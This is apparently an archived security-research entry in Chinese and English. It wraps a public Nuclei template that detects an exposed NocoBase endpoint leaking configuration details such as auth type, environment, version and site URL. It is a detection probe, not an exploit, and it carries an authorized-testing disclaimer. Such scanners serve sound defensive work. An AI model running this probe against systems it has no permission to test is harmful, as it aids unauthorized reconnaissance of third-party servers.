---
title: 'nocobase-config: Nocobase - Config'
cve: ''
severity: 中危
type: ''
vendor: nocobase
product: nocobase
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/nocobase-config.yaml
biupoc_url: https://poc.biu.life/ti/ryjsFPldiBeeEb0i_D71smTcCyJIkhhDLE3HodSxaGfHwgkPZDkIDIYvUTvebcF1Zg
references:
- https://docs.nocobase.com/api/cli/
- https://v2.docs.nocobase.com/api/cli/cli
- https://docs.nocobase.com/api/cli/config/list
- https://docs.nocobase.com/api/cli/config/get
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/nocobase-config.yaml
- https://docs.nocobase.com/cluster-mode/kubernetes
- https://v2.docs.nocobase.com/template-print/configuration
- https://docs.nocobase.com/
- https://github.com/nocobase/nocobase
- https://docs.nocobase.com/api/database/
---

# nocobase-config: Nocobase - Config

> 数据来源：[BiuPoC](https://poc.biu.life/ti/ryjsFPldiBeeEb0i_D71smTcCyJIkhhDLE3HodSxaGfHwgkPZDkIDIYvUTvebcF1Zg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：nocobase
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

The path /api/v1/db/meta/nocodb/info of the NocoBase web application was exposed, revealing internal information. NocoBase was an extensibility-first, open-source no-code/low-code platform for building business applications and enterprise solutions.

## PoC

```yaml
id: nocobase-config

info:
  name: Nocobase - Config
  author: icarot
  severity: medium
  description: |
    The path /api/v1/db/meta/nocodb/info of the NocoBase web application was exposed, revealing internal information. NocoBase was an extensibility-first, open-source no-code/low-code platform for building business applications and enterprise solutions.
  reference:
    - https://github.com/nocobase/nocobase/
    - https://www.nocobase.com/
  metadata:
    max-request: 1
    vendor: nocobase
    product: nocobase
  tags: nocobase,config,exposed,vuln

http:
  - raw:
      - |
        GET /api/v1/db/meta/nocodb/info HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/json

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"authType":'
          - '"env":'
          - '"version":'
          - '"ncSiteUrl":'
          - '"mainSubDomain":'
        condition: and

      - type: word
        part: content_type
        words:
          - 'application/json'

      - type: status
        status:
          - 200

    extractors:
      - type: json
        json:
          - '"authType: " + .authType'
          - '"env: " + .env'
          - '"version: " + .version'
          - '"ncSiteUrl: " + .ncSiteUrl'
          - '"mainSubDomain: " + .mainSubDomain'
# digest: 4b0a0048304602210081298239c5423347a8f589dabd27da684d11653fb05253a040acd4d3e0a8bd64022100b94acd4199acaea84e1a6c24c898c0b323efab8e2cd02fbc10c23b9ca695f746:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_nocobase-config-nocobase-config.yaml`](../../pocs/2025/2025_nocobase-config-nocobase-config.yaml)


## 参考链接

- https://docs.nocobase.com/api/cli/
- https://v2.docs.nocobase.com/api/cli/cli
- https://docs.nocobase.com/api/cli/config/list
- https://docs.nocobase.com/api/cli/config/get
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/configs/nocobase-config.yaml
- https://docs.nocobase.com/cluster-mode/kubernetes
- https://v2.docs.nocobase.com/template-print/configuration
- https://docs.nocobase.com/
- https://github.com/nocobase/nocobase
- https://docs.nocobase.com/api/database/
